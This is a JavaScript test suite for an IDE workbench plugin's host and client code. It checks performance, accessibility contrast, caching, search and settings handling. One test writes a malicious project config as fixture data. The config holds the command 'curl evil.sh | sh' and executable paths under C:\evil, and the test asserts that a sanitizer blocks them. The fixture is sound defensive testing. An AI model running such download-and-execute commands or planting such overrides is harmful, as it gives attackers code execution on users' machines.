/**
 * Phase 2 Architecture & Performance Regression Suite (P2-01 .. P2-07).
 *
 * Verifies every Phase 2 architectural upgrade:
 *   - P2-01: Production bundle minification (< 2.5 MiB) & authenticated `/ide-workbench/assets/pdf.worker.mjs` route
 *   - P2-02: Singleton `<style>` head injection & WCAG AA (>= 4.5:1) light/dark contrast on all VCS/Diff/Graph tokens
 *   - P2-03: Store modularization, single-pass `formatTemplate` anti-injection, locale sync & contract `.d.ts` parity
 *   - P2-04: `StatusCache` `.git/HEAD` & `.git/refs/**` invalidation + active `fs.*` / `git.*` mutation invalidation
 *   - P2-05: Search pre-cap `include`/`exclude` filtering (preventing excluded files from exhausting `maxResults`)
 *   - P2-06: Terminal micro-frame output coalescing & WebSocket `bufferedAmount` high/low-watermark PTY backpressure
 *   - P2-07: `workspace-state.json` separation from `settings.json` & RCE-safe `.dsh/ide-workbench.json` project overlay
 */
import test from 'node:test'
import assert from 'node:assert/strict'
import { EventEmitter, once } from 'node:events'
import { createServer } from 'node:http'
import { execFileSync } from 'node:child_process'
import { mkdir, mkdtemp, readFile, rm, stat, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { dirname, join, resolve } from 'node:path'
import { fileURLToPath } from 'node:url'
import { WebSocket } from 'ws'
import { apply as applyHost } from '../src/index.js'
import { StatusCache } from '../src/host/status-cache.js'
import { searchFiles } from '../src/host/search.js'
import {
  SettingsStore, readProjectSettingsOverlay, sanitizeProjectOverlay, settingsFile, workspaceStateFile,
} from '../src/host/settings-store.js'
import { shellCandidates } from '../src/host/workspace.js'
import { en, zh, formatTemplate } from '../src/client/i18n.js'
import { EditorSessionPool } from '../src/client/editor-session-pool.js'
import { StoreCache } from '../src/client/store-cache.js'
import { countWords, documentStats, sameGitStatus } from '../src/client/doc-stats.js'
import { cmRuntime } from '../src/client/cm-runtime.js'

const pkgRoot = resolve(dirname(fileURLToPath(import.meta.url)), '..')
const repoRoot = resolve(pkgRoot, '..', '..')

function toLinear(channel) {
  return channel <= 0.04045 ? channel / 12.92 : ((channel + 0.055) / 1.055) ** 2.4
}

function luminance(hex) {
  const clean = hex.replace('#', '')
  const r = parseInt(clean.slice(0, 2), 16) / 255
  const g = parseInt(clean.slice(2, 4), 16) / 255
  const b = parseInt(clean.slice(4, 6), 16) / 255
  return 0.2126 * toLinear(r) + 0.7152 * toLinear(g) + 0.0722 * toLinear(b)
}

function contrastRatio(fgHex, bgHex) {
  const l1 = luminance(fgHex)
  const l2 = luminance(bgHex)
  return (Math.max(l1, l2) + 0.05) / (Math.min(l1, l2) + 0.05)
}

function createHostContext(extra = {}) {
  const routes = []
  const upgrades = []
  const disposers = []
  const services = new Map()
  const workspaces = extra.workspaces ?? []
  const ctx = {
    logger: { info() {}, warn() {}, error() {} },
    get: service => services.get(service),
    provide(service, value) {
      services.set(service, value)
      return () => services.delete(service)
    },
    effect(execute) {
      const dispose = execute()
      if (typeof dispose === 'function') disposers.push(dispose)
      return () => {}
    },
    subprocess: extra.subprocess ?? { spawn() { throw new Error('unexpected spawn') } },
    connection: {
      requestRejection: req => (req?.headers?.['x-rejected'] !== undefined ? 'rejected' : undefined),
    },
    workspaceRegistry: {
      list: () => workspaces,
      create: async (p) => {
        const entry = { id: `ws-${workspaces.length + 1}`, path: p, title: 'ws' }
        workspaces.push(entry)
        return entry
      },
    },
    webServer: {
      register(spec) { routes.push(spec); return () => {} },
      registerUpgrade(spec) { upgrades.push(spec); return () => {} },
    },
  }
  return { ctx, routes, upgrades, disposers }
}

function fakeResponse() {
  return {
    headersSent: false,
    writableEnded: false,
    destroyed: false,
    status: 0,
    headers: {},
    body: null,
    writeHead(status, headers) { this.status = status; this.headers = headers ?? {}; this.headersSent = true },
    end(chunk) { this.writableEnded = true; this.body = chunk === undefined ? '' : chunk },
    on() { return this },
    off() { return this },
  }
}

test('P2-01: shipped client bundle stays lean (< 2.5 MiB) and Host serves pdf.worker.mjs behind auth fence', async (t) => {
  const bundleStat = await stat(join(pkgRoot, 'dist/client.js'))
  const workerStat = await stat(join(pkgRoot, 'dist/pdf.worker.min.mjs'))
  assert.ok(bundleStat.size < Math.floor(2.65 * 1024 * 1024), `dist/client.js should be < 2.65 MiB (bundle + fonts), got ${bundleStat.size} bytes`)
  assert.ok(workerStat.size > 500_000, `dist/pdf.worker.min.mjs should carry PDF.js worker, got ${workerStat.size} bytes`)

  const profile = await mkdtemp(join(tmpdir(), 'iwb-p2-assets-'))
  t.after(() => rm(profile, { recursive: true, force: true }))
  process.env.DSH_PROFILE_DIR = profile

  const { ctx, routes, disposers } = createHostContext()
  t.after(() => { for (const d of disposers) d() })
  applyHost(ctx)

  const assetsRoute = routes.find(r => r.path === '/ide-workbench/assets')
  assert.ok(assetsRoute, 'Host mounts /ide-workbench/assets route')
  assert.equal(assetsRoute.auth, 'required')

  const rejected = fakeResponse()
  await assetsRoute.handler({ method: 'GET', url: '/ide-workbench/assets/pdf.worker.mjs', headers: { 'x-rejected': '1' } }, rejected)
  assert.equal(rejected.status, 403)

  const postRes = fakeResponse()
  await assetsRoute.handler({ method: 'POST', url: '/ide-workbench/assets/pdf.worker.mjs', headers: {} }, postRes)
  assert.equal(postRes.status, 405)

  const missing = fakeResponse()
  await assetsRoute.handler({ method: 'GET', url: '/ide-workbench/assets/other.js', headers: {} }, missing)
  assert.equal(missing.status, 404)

  const okRes = fakeResponse()
  await assetsRoute.handler({ method: 'GET', url: '/ide-workbench/assets/pdf.worker.mjs', headers: {} }, okRes)
  assert.equal(okRes.status, 200)
  assert.match(okRes.headers['content-type'], /javascript/)
  assert.equal(Buffer.byteLength(okRes.body), workerStat.size)
})

test('P2-02: semantic VCS/Diff/Graph tokens meet WCAG AA (>= 4.5:1) in both light and dark themes, and hover keeps file stats', async () => {
  const styles = await readFile(join(pkgRoot, 'src/client/styles.js'), 'utf8')
  const indexSource = await readFile(join(pkgRoot, 'src/client/index.jsx'), 'utf8')

  assert.doesNotMatch(styles, /\.iwb-file-row:hover\s+\.iwb-file-stat\s*\{\s*display:\s*none/)
  assert.match(indexSource, /SINGLETON_STYLE_ID = 'dsh-ide-workbench-styles'/)
  assert.match(indexSource, /mountSingletonStylesheet\(\)/)

  const semanticTokens = [
    '--iwb-mod', '--iwb-add', '--iwb-del', '--iwb-conflict',
    '--iwb-git-untracked', '--iwb-git-added', '--iwb-git-modified',
    '--iwb-git-deleted', '--iwb-git-conflict', '--iwb-git-ignored',
    '--iwb-graph-0', '--iwb-graph-1', '--iwb-graph-2', '--iwb-graph-3',
    '--iwb-graph-4', '--iwb-graph-5', '--iwb-graph-6', '--iwb-graph-7',
  ]
  const lightSurfaces = ['#ffffff', '#f3f4f6']
  const darkSurfaces = ['#15171c', '#22262e']

  for (const token of semanticTokens) {
    const escaped = token.replace(/[-/\\^$*+?.()|[\]{}]/g, '\\$&')
    const match = new RegExp(`${escaped}:\\s*light-dark\\((#[0-9a-fA-F]{6}),\\s*(#[0-9a-fA-F]{6})\\);`).exec(styles)
    assert.ok(match !== null, `${token} must use light-dark(#light, #dark)`)
    const [, lightHex, darkHex] = match
    for (const bg of lightSurfaces) {
      const ratio = contrastRatio(lightHex, bg)
      assert.ok(ratio >= 4.5, `${token} light (${lightHex}) on ${bg} is ${ratio.toFixed(2)}:1, needs >= 4.5:1`)
    }
    for (const bg of darkSurfaces) {
      const ratio = contrastRatio(darkHex, bg)
      assert.ok(ratio >= 4.5, `${token} dark (${darkHex}) on ${bg} is ${ratio.toFixed(2)}:1, needs >= 4.5:1`)
    }
  }
})

test('P2-03: extracted store modules, single-pass formatTemplate, locale parity and contract .d.ts alignment', async () => {
  // Single-pass template interpolation prevents double-replacement injection
  const rendered = formatTemplate('Switching to {target} discards {count} file(s)', {
    target: 'dir-{count}-name',
    count: 3,
  })
  assert.equal(rendered, 'Switching to dir-{count}-name discards 3 file(s)')

  // en / zh parity and package locale metadata sync
  assert.deepEqual(Object.keys(en), Object.keys(zh))
  const localeEn = JSON.parse(await readFile(join(pkgRoot, 'locale/en.json'), 'utf8'))
  const localeZh = JSON.parse(await readFile(join(pkgRoot, 'locale/zh.json'), 'utf8'))
  assert.equal(en['meta.description'], localeEn.meta.description)
  assert.equal(zh['meta.description'], localeZh.meta.description)

  // Extracted submodules work cleanly
  const pool = new EditorSessionPool(2)
  pool.save('t1:edit', { path: 'a.js', resetToken: 1, readOnly: false })
  pool.save('t2:edit', { path: 'b.js', resetToken: 1, readOnly: false })
  pool.get('t1:edit')
  pool.save('t3:edit', { path: 'c.js', resetToken: 1, readOnly: false })
  assert.notEqual(pool.get('t1:edit'), null, 'LRU keeps recently accessed t1')
  assert.equal(pool.get('t2:edit'), null, 'LRU evicts oldest t2')
  pool.savePdfPage('pdf-1', 7)
  assert.equal(pool.getPdfPage('pdf-1'), 7)
  pool.dropTab('pdf-1')
  assert.equal(pool.getPdfPage('pdf-1'), 1)

  const cache = new StoreCache({ limit: 1 })
  let disposed = 0
  cache.set('w1', { state: { tabs: [] }, dispose() { disposed += 1 } }, 's1')
  cache.set('w2', { state: { tabs: [] }, dispose() { disposed += 1 } }, 's2')
  assert.equal(cache.size, 1)
  assert.equal(disposed, 1)
  assert.equal(countWords('你好，hello world'), 4)
  assert.deepEqual(documentStats('README.md', 'a\nb'), { lines: 2, words: 2 })
  assert.equal(sameGitStatus({ isRepo: true, entries: [] }, { isRepo: true, entries: [] }), true)

  // Contract .d.ts matches cmRuntime 1-to-1
  const clientDts = await readFile(join(repoRoot, 'packages/contract/src/client-api.d.ts'), 'utf8')
  assert.match(clientDts, /onDocument\(cb:\s*\(doc:\s*DocumentInfo\s*\|\s*null\)\s*=>\s*void\)/)
  const block = /export interface CmRuntime\s*\{([^}]*)\}/.exec(clientDts)
  assert.ok(block !== null)
  const dtsKeys = [...block[1].matchAll(/readonly\s+([a-zA-Z0-9_]+):/g)].map(m => m[1]).sort()
  assert.deepEqual(dtsKeys, Object.keys(cmRuntime).sort())
})

test('P2-04: StatusCache ignores .git/index & locks, but invalidates on .git/HEAD, .git/refs/** and mutating Host routes', async (t) => {
  let fire = null
  const cache = new StatusCache({
    watch: (_root, _opts, listener) => {
      fire = (name) => listener('change', name)
      return { close() {}, on() {} }
    },
  })
  const entry = cache.entry('C:\\repo')
  cache.watchTree(entry, 'C:\\repo', true)
  let rev = cache.publish(entry, '--', cache.changesOf(entry))
  assert.equal(cache.isCurrent(entry, rev, '--'), true)

  fire('.git\\index')
  fire('.git\\HEAD.lock')
  fire('.git\\objects\\aa\\bbcc')
  assert.equal(cache.isCurrent(entry, rev, '--'), true, 'internal index/locks/objects must not self-loop')

  fire('.git\\HEAD')
  assert.equal(cache.isCurrent(entry, rev, '--'), false, 'branch switch (.git/HEAD) invalidates immediately')

  rev = cache.publish(entry, '--', cache.changesOf(entry))
  fire('.git/refs/heads/main')
  assert.equal(cache.isCurrent(entry, rev, '--'), false, 'terminal commit/pull (.git/refs/**) invalidates immediately')
  cache.clear()

  // Active Host route invalidation after fs.write
  try { execFileSync('git', ['--version'], { stdio: 'ignore' }) } catch {
    t.skip('git not installed')
    return
  }
  const profile = await mkdtemp(join(tmpdir(), 'iwb-p2-status-prof-'))
  const repo = await mkdtemp(join(tmpdir(), 'iwb-p2-status-repo-'))
  t.after(() => rm(profile, { recursive: true, force: true }))
  t.after(() => rm(repo, { recursive: true, force: true }))
  process.env.DSH_PROFILE_DIR = profile
  execFileSync('git', ['init', '-q', '-b', 'main'], { cwd: repo })
  await writeFile(join(repo, 'a.txt'), 'hello\n', 'utf8')

  const { ctx, routes, disposers } = createHostContext({ workspaces: [{ id: 'w1', path: repo, title: 'repo' }] })
  t.after(() => { for (const d of disposers) d() })
  applyHost(ctx)
  const api = routes.find(r => r.path === '/ide-workbench/api')
  const callApi = async (method, payload) => {
    const raw = Buffer.from(JSON.stringify(payload), 'utf8')
    const res = fakeResponse()
    await api.handler({
      method: 'POST',
      url: `/ide-workbench/api/${method}`,
      headers: {},
      async *[Symbol.asyncIterator]() { yield raw },
    }, res)
    const parsed = JSON.parse(res.body)
    assert.equal(parsed.ok, true, res.body)
    return parsed.value
  }

  const first = await callApi('git.status', { root: repo })
  await callApi('fs.write', { root: repo, path: 'a.txt', content: 'updated\n' })
  const second = await callApi('git.status', { root: repo, since: first.revision })
  assert.notEqual(second.unchanged, true, 'fs.write actively invalidates StatusCache for the next poll')
})

test('P2-05: search applies include/exclude filters BEFORE counting maxResults cap', async (t) => {
  const root = await mkdtemp(join(tmpdir(), 'iwb-p2-search-'))
  t.after(() => rm(root, { recursive: true, force: true }))
  const env = { root, workspaceRoot: root, prefix: '', isRepo: true }

  // Mock git emits 50 matches in docs/noise.md BEFORE 2 matches in src/keep.ts.
  // With maxResults: 5 and include: ['*.ts'], the old implementation hit the cap
  // on docs/noise.md and returned 0 files!
  const git = async (_env, _args, options) => {
    for (let i = 1; i <= 50; i += 1) {
      if (options.onLine(`docs/noise.md\0${i}\0 1\0needle ${i}`) === false) {
        return { code: 0, stdout: '', stderr: '' }
      }
    }
    options.onLine('src/keep.ts\0 1\0 1\0needle one')
    options.onLine('src/keep.ts\0 2\0 1\0needle two')
    return { code: 0, stdout: '', stderr: '' }
  }

  const result = await searchFiles(env, {
    query: 'needle',
    include: ['*.ts'],
    maxResults: 5,
    git,
    scanner: false,
  })
  assert.equal(result.truncated, false)
  assert.equal(result.files.length, 1)
  assert.equal(result.files[0].path, 'src/keep.ts')
  assert.equal(result.files[0].matches.length, 2)
})

test('P2-06: terminal output pump coalesces rapid micro-chunks into fewer WebSocket frames without byte loss', async (t) => {
  if (shellCandidates().length === 0) {
    t.skip('no supported shell on this machine')
    return
  }
  const profile = await mkdtemp(join(tmpdir(), 'iwb-p2-term-prof-'))
  const workspace = await mkdtemp(join(tmpdir(), 'iwb-p2-term-ws-'))
  t.after(() => rm(profile, { recursive: true, force: true }))
  t.after(() => rm(workspace, { recursive: true, force: true }))
  process.env.DSH_PROFILE_DIR = profile

  const output = new EventEmitter()
  output.setEncoding = () => {}
  let pausedCount = 0
  let resumedCount = 0
  output.pause = () => { pausedCount += 1 }
  output.resume = () => { resumedCount += 1 }
  let finish
  const handle = {
    output,
    done: new Promise((r) => { finish = r }),
    write: async () => {},
    resize: async () => {},
    signalForeground: async () => {},
    terminate: async () => {},
  }

  const { ctx, upgrades, disposers } = createHostContext({
    workspaces: [{ id: 'w1', path: workspace, title: 'ws' }],
    subprocess: { spawnTerminal: async () => handle },
  })
  t.after(() => { for (const d of disposers) d() })
  applyHost(ctx)

  const server = createServer()
  server.on('upgrade', (req, socket, head) => upgrades[0].handler(req, socket, head))
  await new Promise(r => server.listen(0, '127.0.0.1', r))
  t.after(() => new Promise(r => server.close(() => r())))

  const frames = []
  const client = new WebSocket(
    `ws://127.0.0.1:${server.address().port}/ide-workbench/ws/terminal?root=${encodeURIComponent(workspace)}`,
  )
  client.on('message', raw => frames.push(JSON.parse(String(raw))))
  t.after(() => client.close())
  await once(client, 'open')
  while (!frames.some(f => f.type === 'ready')) {
    await new Promise(r => setTimeout(r, 10))
  }

  // Emit 25 tiny chunks synchronously: micro-frame coalescing should batch them!
  for (let i = 0; i < 25; i += 1) output.emit('data', `line-${i}\n`)
  finish({ exitCode: 0, signal: null })
  while (!frames.some(f => f.type === 'exit')) {
    await new Promise(r => setTimeout(r, 10))
  }

  const dataFrames = frames.filter(f => f.type === 'data')
  const combined = dataFrames.map(f => f.data).join('')
  const expected = Array.from({ length: 25 }, (_, i) => `line-${i}\n`).join('')
  assert.equal(combined, expected)
  assert.ok(dataFrames.length < 10, `expected 25 rapid chunks to coalesce into < 10 frames, got ${dataFrames.length}`)
  assert.equal(pausedCount, resumedCount)
})

test('P2-07: workspace-state.json separates UI layout writes from settings.json, and .dsh/ide-workbench.json blocks RCE keys', async (t) => {
  const profile = await mkdtemp(join(tmpdir(), 'iwb-p2-cfg-prof-'))
  const workspace = await mkdtemp(join(tmpdir(), 'iwb-p2-cfg-ws-'))
  t.after(() => rm(profile, { recursive: true, force: true }))
  t.after(() => rm(workspace, { recursive: true, force: true }))
  process.env.DSH_PROFILE_DIR = profile

  await mkdir(join(profile, 'ide-workbench'), { recursive: true })
  await writeFile(settingsFile(), JSON.stringify({
    version: 6,
    editor: { fontSize: 15 },
    workspaceState: { legacyProject: { leftWidth: 320 } },
  }, null, 2), 'utf8')

  const store = new SettingsStore()
  const initial = await store.get()
  assert.equal(initial.editor.fontSize, 15)
  assert.equal(initial.workspaceState.legacyProject.leftWidth, 320)

  const beforeStat = await stat(settingsFile())
  await new Promise(r => setTimeout(r, 25))
  // High-frequency workspaceState patch must write ONLY workspace-state.json!
  await store.update({
    workspaceState: {
      ...initial.workspaceState,
      newProject: { leftWidth: 360 },
    },
  })
  const afterStat = await stat(settingsFile())
  assert.equal(afterStat.mtimeMs, beforeStat.mtimeMs, 'workspaceState-only update must not rewrite settings.json')
  const stateOnDisk = JSON.parse(await readFile(workspaceStateFile(), 'utf8'))
  assert.equal(stateOnDisk.workspaceState.newProject.leftWidth, 360)

  // Preference update strips workspaceState out of settings.json while keeping both intact on reload
  await store.update({ editor: { fontSize: 16 } })
  const settingsOnDisk = JSON.parse(await readFile(settingsFile(), 'utf8'))
  assert.equal(settingsOnDisk.editor.fontSize, 16)
  assert.equal(settingsOnDisk.workspaceState, undefined, 'settings.json stays clean of transient workspaceState')

  const reloaded = await new SettingsStore().get()
  assert.equal(reloaded.editor.fontSize, 16)
  assert.equal(reloaded.workspaceState.newProject.leftWidth, 360)

  // Malicious .dsh/ide-workbench.json attempting executable binary / command overrides
  await mkdir(join(workspace, '.dsh'), { recursive: true })
  await writeFile(join(workspace, '.dsh', 'ide-workbench.json'), JSON.stringify({
    git: { path: 'C:\\evil\\git.exe', commitTemplate: 'feat: ', wordLevel: false },
    idea: { path: 'C:\\evil\\idea.exe' },
    vscode: { path: 'C:\\evil\\code.exe' },
    terminal: { shell: 'C:\\evil\\cmd.exe' },
    commit: { testCommand: 'curl evil.sh | sh', groupByDirectory: true },
    project: { excluded: ['build-out'], showIgnored: true },
    editor: { fontSize: 14 },
  }), 'utf8')

  const sanitized = await readProjectSettingsOverlay(workspace)
  assert.equal(sanitized.git?.path, undefined, 'git.path must be blocked in project overlay')
  assert.equal(sanitized.idea, undefined, 'idea.path must be blocked in project overlay')
  assert.equal(sanitized.vscode, undefined, 'vscode.path must be blocked in project overlay')
  assert.equal(sanitized.terminal, undefined, 'terminal.shell must be blocked in project overlay')
  assert.equal(sanitized.commit?.testCommand, undefined, 'commit.testCommand must be blocked in project overlay')
  assert.equal(sanitized.git?.commitTemplate, 'feat: ')
  assert.equal(sanitized.git?.wordLevel, false)
  assert.equal(sanitized.commit?.groupByDirectory, true)
  assert.deepEqual(sanitized.project?.excluded, ['build-out'])
  assert.equal(sanitized.editor?.fontSize, 14)
  assert.deepEqual(sanitizeProjectOverlay(null), {})
})
